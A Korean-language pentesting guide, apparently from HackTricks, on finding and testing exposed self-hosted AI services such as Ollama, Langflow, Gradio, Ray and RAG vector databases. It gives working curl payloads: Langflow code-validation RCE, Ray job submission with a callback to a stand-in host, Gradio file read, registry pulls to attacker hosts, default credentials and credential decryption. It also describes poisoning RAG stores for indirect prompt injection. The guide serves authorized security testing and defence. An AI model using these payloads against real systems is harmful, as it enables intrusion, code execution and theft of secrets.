# <span class="translation-source-anchor" id="exposed-self-hosted-ai-services"></span>노출된 자체 호스팅 AI 서비스

{{#include ../banners/hacktricks-training.md}}

AI 기능을 구축하는 팀은 자체 모델 실행기, 에이전트 빌더, 데모 UI, 컴퓨팅 클러스터, 벡터 데이터베이스를 운영하는 경우가 많습니다. 이러한 도구 중 상당수는 노트북이나 폐쇄된 연구실 네트워크용으로 설계되어 **기본적으로 인증 기능이 없거나** 인증을 간편하게 우회하는 기능이 활성화된 상태로 제공됩니다. 공격자가 이러한 서비스에 접근할 수 있을 때 발생하는 피해는 대체로 다음 유형 중 하나에 해당합니다:

- GPU와 모델을 무료로 사용하고 비공개 모델을 탈취할 수 있습니다.
- 프롬프트, 문서, 임베딩이 유출될 수 있습니다.
- 프로세스 환경 변수에 저장된 비밀 정보(LLM 제공업체 키, 클라우드 자격 증명)가 유출될 수 있습니다.
- 일부 API는 **기능의 일부로** 코드를 실행하므로 코드 실행이 가능합니다.

이 페이지에서는 이러한 서비스를 찾는 방법과 각 유형의 API에서 테스트할 항목을 설명합니다. 자체 호스팅 추론 서버와 llama.cpp `/slots` 정보 유출을 강화하는 방법은 [자체 호스팅 LLM 추론 강화](AI-Self-Hosted-LLM-Inference-Hardening.md#prompt-leakage-via-debug-and-monitoring-endpoints)를 참조하세요. 악성 모델 파일에 대해서는 [AI 모델 RCE](AI-Models-RCE.md)를 참조하세요.

## <span class="translation-source-anchor" id="fingerprinting"></span>지문 식별

인증 정보 없이 다음 요청을 전송하세요. 예상 필드가 포함된 JSON 응답으로 제품을 식별할 수 있으며, 버전까지 확인되는 경우가 많아 아래 검사 항목 중 어떤 항목이 적용되는지 알 수 있습니다. 포트는 문서에 명시된 기본값이거나 공식 실행 예제에서 사용하는 포트입니다.<sup>[[1]](#references)[[2]](#references)[[3]](#references)[[4]](#references)[[5]](#references)[[6]](#references)[[7]](#references)[[8]](#references)[[9]](#references)[[10]](#references)[[11]](#references)[[12]](#references)[[13]](#references)[[14]](#references)</sup>

| 제품 | 일반 포트 | 인증되지 않은 요청 | 식별 기준 |
| --- | --- | --- | --- |
| Ollama | 11434 | `GET /api/version`, `GET /api/tags` | 버전 JSON, 로컬 모델 목록 |
| Langflow | 7860 | `GET /api/v1/version` | Langflow 버전 JSON |
| Gradio | 7860 | `GET /config` | Gradio 버전 및 구성 요소 ID가 포함된 앱 구성 |
| Ray 대시보드 | 8265 | `GET /api/version`, `GET /api/jobs/` | `ray_version`, 제출된 작업 목록 |
| Chroma | 8000 | `GET /api/v2/heartbeat`, `GET /api/v2/version` | 하트비트 값, Chroma 버전 |
| Qdrant | 6333 | `GET /`, `GET /collections` | Qdrant 버전, 컬렉션 목록 |
| Weaviate | - | `GET /v1/meta`, `GET /v1/schema` | Weaviate 버전, 클래스 |
| Milvus | 19530 | `POST /v2/vectordb/collections/list` | 컬렉션 목록 또는 인증 오류 |

이러한 서비스는 경로 접두사(예: `/ollama/` 또는 `/ray/`) 아래에서 리버스 프록시를 통해 공개되는 경우도 많으므로, JavaScript 번들이나 API 문서에서 찾은 접두사가 있으면 해당 접두사를 붙여 요청을 반복하세요.

## <span class="translation-source-anchor" id="unauthenticated-inference-and-model-management-apis"></span>인증되지 않은 추론 및 모델 관리 API

모델 실행기는 일반적으로 추론 경로와 관리 경로를 하나로 혼합한 REST API를 노출합니다. Ollama가 좋은 예입니다. 기본적으로 내장 인증 기능이 없고 `127.0.0.1:11434`에 바인딩되며, `OLLAMA_HOST`를 사용해 바인딩 주소를 변경합니다.<sup>[[1]](#references)[[15]](#references)</sup> 공식 Docker 이미지는 컨테이너 내부에서 `OLLAMA_HOST=0.0.0.0:11434`를 설정합니다. `EXPOSE 11434`를 선언하고 `USER` 명령이 없으므로, 컨테이너에서 서버는 root로 실행됩니다.<sup>[[16]](#references)</sup> `EXPOSE`는 호스트에 포트를 공개하지 않으므로, 호스트에서 접근 가능한지는 배포 방식에 따라 달라집니다. 문서에 안내된 `docker run` 명령은 `-p 11434:11434`를 사용하며, Docker는 호스트 IP가 지정되지 않는 한 이러한 매핑을 모든 호스트 인터페이스에 공개합니다.<sup>[[17]](#references)[[18]](#references)</sup>

각 경로 그룹을 통해 공격자가 할 수 있는 일:<sup>[[2]](#references)</sup>

| 경로 | 인증되지 않은 경우의 영향 |
| --- | --- |
| `GET /api/tags`, `GET /api/ps` | 비공개 사용자 지정 모델을 포함한 로컬 및 로드된 모델 목록 |
| `POST /api/show` | Modelfile, 템플릿, **시스템 프롬프트**를 포함한 모델 세부 정보 |
| `POST /api/generate`, `/api/chat`, `/api/embed` | 피해자 하드웨어에서 무료로 추론 실행 |
| `POST /api/pull`, `/api/push` | 공격자가 지정한 레지스트리에서 서버가 모델을 다운로드하거나 해당 레지스트리에 모델을 업로드하도록 함 |
| `POST /api/create`, `/api/copy`, `DELETE /api/delete` | 모델 생성, 덮어쓰기 또는 삭제 |

```bash
curl -s http://target:11434/api/tags
curl -s http://target:11434/api/show -d '{"model":"<name from /api/tags>"}'
# Outbound fetch to a registry you control: only look for the callback
curl -s http://target:11434/api/pull -d '{"model":"<your-host>/library/test:latest","insecure":true}'
```

인증 정보 없이 모델 목록이 반환되는 것만으로도 이미 노출이 입증됩니다. 사용자 지정 모델에는 `/api/show`에 내부 시스템 프롬프트가 포함되어 있는 경우가 많습니다. 호스트로 풀을 요청하면 서버가 공격자가 지정한 레지스트리에서 매니페스트를 가져온다는 사실이 드러납니다. 사용자의 레지스트리로 `/api/push`를 요청하면 정보 노출이 모델 탈취로 이어집니다. 실제 대상을 상대로 생성 또는 삭제 경로를 호출하지 마세요.

레지스트리에서 풀하는 작업은 파서 공격 표면이기도 합니다. 서버가 원격 매니페스트의 값을 사용해 블롭을 저장하기 때문입니다. Probllama(CVE-2024-37032, Ollama 0.1.34에서 수정됨)에서는 매니페스트의 `digest`를 검증 없이 파일 이름으로 사용했습니다. 따라서 악성 레지스트리는 `../` 시퀀스를 사용해 블롭 디렉터리 바깥에 파일을 쓸 수 있었습니다. 다이제스트가 로컬 파일을 가리키는 조작된 매니페스트를 푸시하면 해당 파일이 공격자의 레지스트리로 유출됐습니다. Wiz는 서버가 루트 권한으로 실행되는 Docker에서 공유 라이브러리를 작성해 `/etc/ld.so.preload`에 추가하는 방식으로 RCE를 달성했습니다. 그런 다음 `/api/chat`을 호출해 새 프로세스가 라이브러리를 로드하도록 했습니다.<sup>[[15]](#references)</sup> 실행기가 임의의 레지스트리에서 풀할 수 있다면 매니페스트 필드를 경로로 변환하는 방식을 확인하세요.

## <span class="translation-source-anchor" id="apis-that-execute-code-by-design"></span>설계상 코드를 실행하는 API

관련 항목: [Flowise의 요청별 워크플로 코드 재정의](../pentesting-web/server-side-javascript-injection.md#per-request-workflow-code-overrides-flowise).

### <span class="translation-source-anchor" id="job-submission-apis"></span>작업 제출 API

분산 컴퓨팅 프레임워크는 코드 실행을 주요 기능으로 제공합니다. 대시보드 포트(8265)의 Ray Jobs API는 `entrypoint` 셸 명령을 받아 클러스터에서 실행합니다.<sup>[[19]](#references)</sup> Oligo의 ShadowRay 조사에 따르면 Jobs API에는 인증이 없으며 대시보드는 `0.0.0.0`에 바인딩됩니다. Ray는 통제된 네트워크 안에서만 실행할 것으로 전제하므로, 이에 해당하는 CVE-2023-48022는 논란의 여지가 있습니다.<sup>[[20]](#references)</sup> Ray 2.52.0에서는 선택적 토큰 인증(`RAY_AUTH_MODE=token`)이 추가됐습니다. Ray 2.59에서는 `ray.init()`으로 시작한 로컬 클러스터에 인증이 기본 활성화됩니다. 사용 가능한 토큰 없이 `ray start --head`를 실행하면 여전히 인증 없이 시작될 수 있습니다. Ray는 2.61에서 기본 인증을 더 폭넓게 적용할 계획이라고 문서화했으므로, 대시보드가 열려 있다고 단정하지 말고 배포된 버전과 실행 모드를 확인하세요.<sup>[[21]](#references)</sup>

```bash
curl -s http://target:8265/api/version
curl -s http://target:8265/api/jobs/   # existing entrypoints often contain secrets
# Only if the scope allows code execution: DNS callback as proof
curl -s -X POST http://target:8265/api/jobs/ -H 'Content-Type: application/json' \
  -d '{"entrypoint":"nslookup <oast-host>","runtime_env":{}}'
```

이런 유형의 대시보드에는 이전 버전에서 조사해 볼 만한 보조 경로도 있습니다. Ray 2.8.1 이전에는 `/log_proxy?url=`이 모든 HTTP(S) URL을 가져왔고(클라우드 메타데이터에 대한 SSRF), `/api/v0/logs/file`은 임의의 `filename` 경로를 허용했습니다. 두 경로 모두 인증이 없었습니다.<sup>[[8]](#references)</sup>

### <span class="translation-source-anchor" id="code-validation-endpoints-that-run-function-definitions"></span>함수 정의를 실행하는 코드 “검증” 엔드포인트

사용자 지정 Python 구성 요소를 받는 에이전트 빌더 중에는 `ast`로 코드를 파싱한 뒤 함수 정의만 `exec()`로 실행해 코드를 “검증”하는 경우가 있습니다. 이는 안전하지 않습니다. Python은 **함수를 정의할 때 데코레이터와 기본 인수 값을 평가**하므로 함수 본문이 실행되지 않더라도 그 안에 넣은 코드는 실행됩니다. Langflow의 `POST /api/v1/validate/code`는 이 방식을 사용했으며, 1.3.0 이전에는 인증이 없었습니다(CVE-2025-3248). 명령 출력이 포함된 예외를 발생시키면 엔드포인트가 응답에 출력을 반환합니다:<sup>[[22]](#references)</sup>

```bash
# Decorator variant
curl -s -X POST -H 'Content-Type: application/json' http://target:7860/api/v1/validate/code \
  -d '{"code": "@exec(\"raise Exception(__import__(\\\"subprocess\\\").check_output(\\\"id\\\"))\")\ndef foo():\n  pass"}'
# Default-argument variant
curl -s -X POST -H 'Content-Type: application/json' http://target:7860/api/v1/validate/code \
  -d '{"code":"def foo(cmd=exec(\"raise Exception(__import__(\\\"subprocess\\\").check_output(\\\"id\\\"))\")):\n  pass"}'
```

사용자 코드를 컴파일, 린트 또는 “검사”하는 모든 엔드포인트에서 이 패턴을 확인하고, 증명에는 DNS 콜백을 사용하는 것이 좋습니다.

#### <span class="translation-source-anchor" id="recover-encrypted-langflow-variables"></span>암호화된 Langflow 변수 복구

Langflow 프로세스에서 코드 실행 권한을 얻은 후, 데이터베이스와 인스턴스 비밀 키를 `LANGFLOW_SECRET_KEY` 또는 생성된 `secret_key` 파일에서 찾습니다.<sup>[[34]](#references)[[37]](#references)</sup> 파일 은 보고된 컨테이너에서 `/app/data/.cache/langflow/secret_key` 경로에 있었지만, 두 경로 모두 배포 환경에 따라 달라집니다. 하지만 두 경로 모두 배포 환경에 따라 달라집니다.<sup>[[34]](#references)</sup> Langflow는 `Credential` 유형의 행을 `variable` 테이블에서 Fernet으로 암호화합니다.<sup>[[34]](#references)[[36]](#references)</sup> 해당 행을 조회하고 저장된 각 비밀 값의 소유자를 확인하려면 `user_id`를 사용합니다.<sup>[[37]](#references)</sup>

```sql
SELECT name, user_id, value FROM variable WHERE type = 'Credential';
```

인스턴스 비밀 키를 Fernet에 직접 전달하지 말고 설치된 Langflow 릴리스의 복호화 헬퍼를 사용합니다.<sup>[[34]](#references)[[35]](#references)</sup> 1.10.0까지는 짧은 비밀 키(32자 미만)에서 시드가 지정된 Python `random`을 통해 Fernet 키를 생성했습니다. 1.10.1부터 새 암호화는 SHA-256으로 키를 도출하며, `get_fernet_for_decryption()`은 레거시 키 대체 방식을 사용해 이전 암호문도 읽을 수 있습니다.<sup>[[34]](#references)[[35]](#references)</sup> 더 긴 비밀 키에는 별도의 base64 패딩 분기가 적용되므로, 올바른 키 도출 방식은 키 길이와 릴리스 버전에 모두 좌우됩니다.<sup>[[34]](#references)[[35]](#references)</sup> 동일한 컨테이너에서 후속 접근을 하려면 [런타임 소켓 노출](../linux-hardening/containers-namespaces/container-security/runtime-api-and-daemon-exposure.md) 및 [클라우드 인스턴스 메타데이터](../linux-hardening/post-exploitation/cloud-instance-metadata.md)를 참조하세요.

### <span class="translation-source-anchor" id="auto-login-and-default-superuser-token-routes"></span>자동 로그인 및 기본 슈퍼유저 토큰 경로

단일 사용자용 도구에는 모든 방문자를 관리자로 로그인시키는 바로 가기가 포함된 경우가 많습니다. Langflow에서 `AUTO_LOGIN`이 활성화되어 있으면 `GET /api/v1/auto_login`은 모든 호출자에게 기본 슈퍼유저의 토큰을 반환합니다. 비활성화되어 있으면 해당 경로는 `Auto login is disabled.`라고 응답합니다.<sup>[[23]](#references)</sup> Langflow OSS 1.0.0부터 1.10.0까지는 기본적으로 이 기능이 활성화되어 있었습니다(CVE-2026-9103). 위의 인증된 코드 검증 경로와 연결하면 인증되지 않은 RCE가 다시 가능해집니다(CVE-2026-9198, Harish Kolla가 보고).<sup>[[24]](#references)[[25]](#references)[[33]](#references)</sup> 현재 공식 릴리스 패키지와 Docker 이미지는 자동 로그인을 비활성화하고 슈퍼유저 비밀번호를 요구하지만, 개발 브랜치에서는 여전히 활성화되어 있습니다.<sup>[[3]](#references)</sup>

```bash
TOKEN=$(curl -s http://target:7860/api/v1/auto_login | jq -r .access_token)
curl -s -H "Authorization: Bearer $TOKEN" http://target:7860/api/v1/users/whoami
```

코드 실행이 없더라도 슈퍼유저 토큰으로 모든 플로와 저장된 제공자 자격 증명에 접근할 수 있습니다. 자동화된 테스트에서 관련 사전 조건을 확인하는 방법은 [웹 블랙박스 AI 펜테스터 봇](Web-Black-Box-AI-Pentester-Bots.md)을 참조하세요.

## <span class="translation-source-anchor" id="file-serving-and-rpc-routes-in-ml-demo-uis"></span>ML 데모 UI의 파일 제공 및 RPC 경로

ML 데모 프레임워크는 일반 경로를 통해 업로드 및 생성된 파일을 제공하고, 프런트엔드가 서버 측 구성 요소 헬퍼를 호출하도록 합니다. Gradio는 이를 위해 `/config`, `/upload` 및 `/file=<path>`를 제공합니다.<sup>[[5]](#references)</sup> 유사한 프레임워크에서 테스트할 만한 두 가지 패턴은 다음과 같습니다.

- **업로드 하위 디렉터리에서의 경로 탐색:** 파일 경로가 임시 폴더 안에서 시작하는지만 확인하는 경우, 먼저 파일을 업로드해 하위 디렉터리를 만든 다음 `../` 또는 `%2e%2e%2f`를 사용해 상위 경로로 빠져나오세요. Gradio 4.0부터 4.10까지(CVE-2023-51449)가 이 방식에 취약했습니다.<sup>[[26]](#references)[[27]](#references)</sup> 클라이언트가 경로를 정규화하지 않도록 `curl --path-as-is`를 사용해 요청을 보내세요.
- **임의 메서드 디스패치:** 사용자 입력을 받아 `getattr(component, fn_name)`을 호출하는 엔드포인트는 공격자가 내부 헬퍼를 호출하도록 허용합니다. 4.13.0 이전에는 Gradio의 `/component_server`가 이런 방식으로 동작했습니다. 4.3부터 4.12까지는 `move_resource_to_block_cache`가 로컬 파일을 무엇이든 캐시에 복사했고, 이 파일은 `/file=`를 통해 다운로드할 수 있었습니다. 3.47부터 3.50.2까지는 다른 헬퍼를 통해 파일 읽기와 전체 응답을 읽는 SSRF가 가능했습니다.<sup>[[26]](#references)[[28]](#references)</sup> 수정된 서버는 서버 함수로 표시되지 않은 헬퍼에 대해 `Function not found.`라고 응답합니다.<sup>[[28]](#references)</sup>

```bash
curl -s http://target:7860/config | jq '.components[].id'
curl -s http://target:7860/component_server -H 'Content-Type: application/json' \
  -d '{"component_id":"1","data":"/etc/hostname","fn_name":"move_resource_to_block_cache","session_hash":"aaa"}'
curl -s 'http://target:7860/file=<returned_path>'
```

Hugging Face Spaces에서 Space 시크릿은 환경 변수이므로 `/proc/self/environ`이 가장 중요한 파일입니다. Horizon3는 HTTP `Range` 헤더를 사용해 이를 읽었습니다.<sup>[[26]](#references)</sup>

## <span class="translation-source-anchor" id="vector-databases-used-by-rag"></span>RAG에서 사용하는 벡터 데이터베이스

RAG는 원본 문서의 청크, 임베딩 및 메타데이터를 벡터 데이터베이스에 저장하고, 어시스턴트는 검색된 상위 결과를 프롬프트에 넣습니다. 따라서 읽기 권한이 있으면 **비공개 문서의 일반 텍스트**가 유출됩니다. 쓰기 권한이 있으면 공격자가 청크를 삽입해 나중에 다른 사용자의 프롬프트에 검색되도록 할 수 있습니다. 이는 지속적인 간접 프롬프트 인젝션입니다([AI 프롬프트](AI-Prompts.md#third-party-or-indirect-prompt-injection) 참조).

자체 호스팅 벡터 데이터베이스의 경우 인증이 설정되어 있는지, 또는 익명 액세스가 활성화되어 있는지 확인하세요:

- **Qdrant**: 자체 배포 인스턴스는 인증 없이 모든 인터페이스에서 수신 대기합니다. 키가 설정된 경우 `api-key` 헤더 또는 `Authorization: Bearer`에 입력합니다. 읽기 전용 키와 컬렉션별 키를 사용할 수도 있습니다.<sup>[[11]](#references)</sup>
- **Chroma**: 인증은 기본적으로 비활성화되어 있습니다. 토큰 인증은 `Authorization` 또는 `X-Chroma-Token`을 사용합니다.<sup>[[29]](#references)</sup>
- **Weaviate**: 익명 액세스가 활성화된 경우 자격 증명이 없는 요청은 `user: anonymous`로 인증되며, 해당 사용자에게 부여된 권한을 모두 받습니다.<sup>[[30]](#references)</sup>
- **Milvus**: `common.security.authorizationEnabled`가 `true`가 아니면 인증은 꺼져 있습니다. 인증을 켜면 기본 `root` 사용자의 비밀번호는 `Milvus`이며 토큰 형식은 `username:password`입니다.<sup>[[31]](#references)[[14]](#references)</sup>

자격 증명 없이 개인정보가 포함된 응답을 받으면 데이터가 노출된 것입니다. 인증이 활성화되어 있다면 변경되지 않은 기본 계정은 별도로 점검하세요:<sup>[[12]](#references)[[10]](#references)[[13]](#references)[[14]](#references)</sup>

```bash
curl -s http://target:6333/collections
curl -s -X POST http://target:6333/collections/<name>/points/scroll -H 'Content-Type: application/json' -d '{"limit":3,"with_payload":true}'
curl -s http://target:8000/api/v2/tenants/default_tenant/databases/default_database/collections
curl -s 'http://target:<weaviate-port>/v1/objects?limit=3'
curl -s -X POST http://target:19530/v2/vectordb/collections/list -H 'Authorization: Bearer root:Milvus' -H 'Content-Type: application/json' -d '{}'
```

페이로드에 문서 텍스트, 사용자 식별자 또는 테넌트 이름이 포함되어 있는지 확인하세요. 프로덕션 데이터를 오염시키지 않고 쓰기 권한을 입증하려면, 범위가 허용하는 경우에만 이름이 명확한 빈 컬렉션을 만들고 즉시 삭제하세요.

이러한 서버에서는 인증이 너무 늦게 적용될 수도 있습니다. Chroma의 Python FastAPI 서버(1.0.0부터 최소 1.5.8까지, CVE-2026-45829)에서 컬렉션 생성 경로는 인증 확인 전에 클라이언트가 제공한 임베딩 함수를 만들었습니다. `trust_remote_code: true`를 사용해 공격자가 제어하는 Hugging Face 모델을 참조하는 구성이면 요청이 거부되더라도 공격자의 코드가 실행되었습니다. Rust 프런트엔드는 영향을 받지 않았습니다.<sup>[[32]](#references)</sup> 요청에 모델 또는 플러그인 구성이 포함된 경우, 자격 증명 없이 테스트하고 모델 저장소로 나가는 요청이 발생하는지 확인하세요.

## <span class="translation-source-anchor" id="references"></span>참고 자료

- [1] [Ollama FAQ](https://github.com/ollama/ollama/blob/main/docs/faq.mdx)
- [2] [Ollama API 문서](https://github.com/ollama/ollama/blob/main/docs/api.md)
- [3] [Langflow README](https://github.com/langflow-ai/langflow/blob/main/README.md)
- [4] [Langflow 소스 코드 - API v1 엔드포인트](https://github.com/langflow-ai/langflow/blob/main/src/backend/base/langflow/api/v1/endpoints.py)
- [5] [Gradio 소스 코드 - routes.py](https://github.com/gradio-app/gradio/blob/main/gradio/routes.py)
- [6] [Gradio 소스 코드 - http_server.py](https://github.com/gradio-app/gradio/blob/main/gradio/http_server.py)
- [7] [Ray 소스 코드 - job_head.py](https://github.com/ray-project/ray/blob/master/python/ray/dashboard/modules/job/job_head.py)
- [8] [Bishop Fox - Ray, 버전 2.6.3, 2.8.0](https://bishopfox.com/blog/ray-versions-2-6-3-2-8-0)
- [9] [Chroma 소스 코드 - Python 클라이언트 기본값](https://github.com/chroma-core/chroma/blob/main/chromadb/__init__.py)
- [10] [Chroma 소스 코드 - FastAPI 서버 경로](https://github.com/chroma-core/chroma/blob/main/chromadb/server/fastapi/__init__.py)
- [11] [Qdrant - 보안](https://qdrant.tech/documentation/security/)
- [12] [Qdrant OpenAPI 사양](https://github.com/qdrant/qdrant/blob/master/docs/redoc/master/openapi.json)
- [13] [Weaviate OpenAPI 사양](https://github.com/weaviate/weaviate/blob/main/openapi-specs/schema.json)
- [14] [Milvus - Milvus 서버에 연결하기](https://milvus.io/docs/connect-to-milvus-server.md)
- [15] [Wiz - Probllama: Ollama 원격 코드 실행 취약점(CVE-2024-37032)](https://www.wiz.io/blog/probllama-ollama-vulnerability-cve-2024-37032)
- [16] [Ollama Dockerfile](https://github.com/ollama/ollama/blob/main/Dockerfile)
- [17] [Ollama Docker 문서](https://github.com/ollama/ollama/blob/main/docs/docker.mdx)
- [18] [Docker - Publishing and exposing ports](https://docs.docker.com/get-started/docker-concepts/running-containers/publishing-ports/)
- [19] [Ray 작업 REST API](https://docs.ray.io/en/latest/cluster/running-applications/job-submission/rest.html)
- [20] [Oligo - ShadowRay: 실제 환경에서 악용된 AI 워크로드 대상 최초의 알려진 공격 캠페인](https://www.oligo.security/blog/shadowray-attack-ai-workloads-actively-exploited-in-the-wild)
- [21] [Ray 토큰 인증](https://docs.ray.io/en/latest/ray-security/token-auth.html)
- [22] [Horizon3.ai - 빠른 속도에서도 안전하지 않음: Langflow AI에서 Python Exec를 악용한 인증 없는 RCE](https://horizon3.ai/attack-research/disclosures/unsafe-at-any-speed-abusing-python-exec-for-unauth-rce-in-langflow-ai/)
- [23] [Langflow 소스 - 로그인 라우터](https://github.com/langflow-ai/langflow/blob/main/src/backend/base/langflow/api/v1/login.py)
- [24] [NVD - CVE-2026-9103](https://nvd.nist.gov/vuln/detail/CVE-2026-9103)
- [25] [NVD - CVE-2026-9198](https://nvd.nist.gov/vuln/detail/CVE-2026-9198)
- [26] [Horizon3.ai - Gradio의 파일 읽기 취약점을 악용해 Hugging Face Spaces에서 비밀 정보 탈취](https://horizon3.ai/attack-research/disclosures/exploiting-file-read-vulnerabilities-in-gradio-to-steal-secrets-from-hugging-face-spaces/)
- [27] [Gradio 권고문 GHSA-6qm2-wpxq-7qh2](https://github.com/gradio-app/gradio/security/advisories/GHSA-6qm2-wpxq-7qh2)
- [28] [`/component_server`에 대한 Gradio 수정 커밋](https://github.com/gradio-app/gradio/commit/24a583688046867ca8b8b02959c441818bdb34a2)
- [29] [Chroma Cookbook - Chroma 네이티브 인증](https://cookbook.chromadb.dev/security/legacy-auth/)
- [30] [Weaviate - 인증](https://docs.weaviate.io/weaviate/configuration/authentication)
- [31] [Milvus - 사용자 액세스 인증](https://milvus.io/docs/authenticate.md)
- [32] [HiddenLayer - 인증 전 제공된 ChromaToast](https://www.hiddenlayer.com/research/chromatoast-served-pre-auth)
- [33] [IBM 보안 공지 - 자동 로그인 우회 및 코드 검증을 통한 인증 없는 원격 코드 실행(CVE-2026-9198)](https://www.ibm.com/support/pages/node/7278927)
- [34] [Langflow 권고 사항 — 취약한 Fernet 키 파생 및 자격 증명 복구](https://github.com/langflow-ai/langflow/security/advisories/GHSA-jxw3-mjmx-3pqm)
- [35] [Langflow 인증 키 파생 및 복호화 소스](https://github.com/langflow-ai/langflow/blob/main/src/backend/base/langflow/services/auth/utils.py)
- [36] [Langflow 변수 저장소 소스](https://github.com/langflow-ai/langflow/blob/main/src/backend/base/langflow/services/variable/service.py)
- [37] [VulnCheck — 같은 공격자, 다른 문](https://www.vulncheck.com/blog/microsoft-secret-hunter)
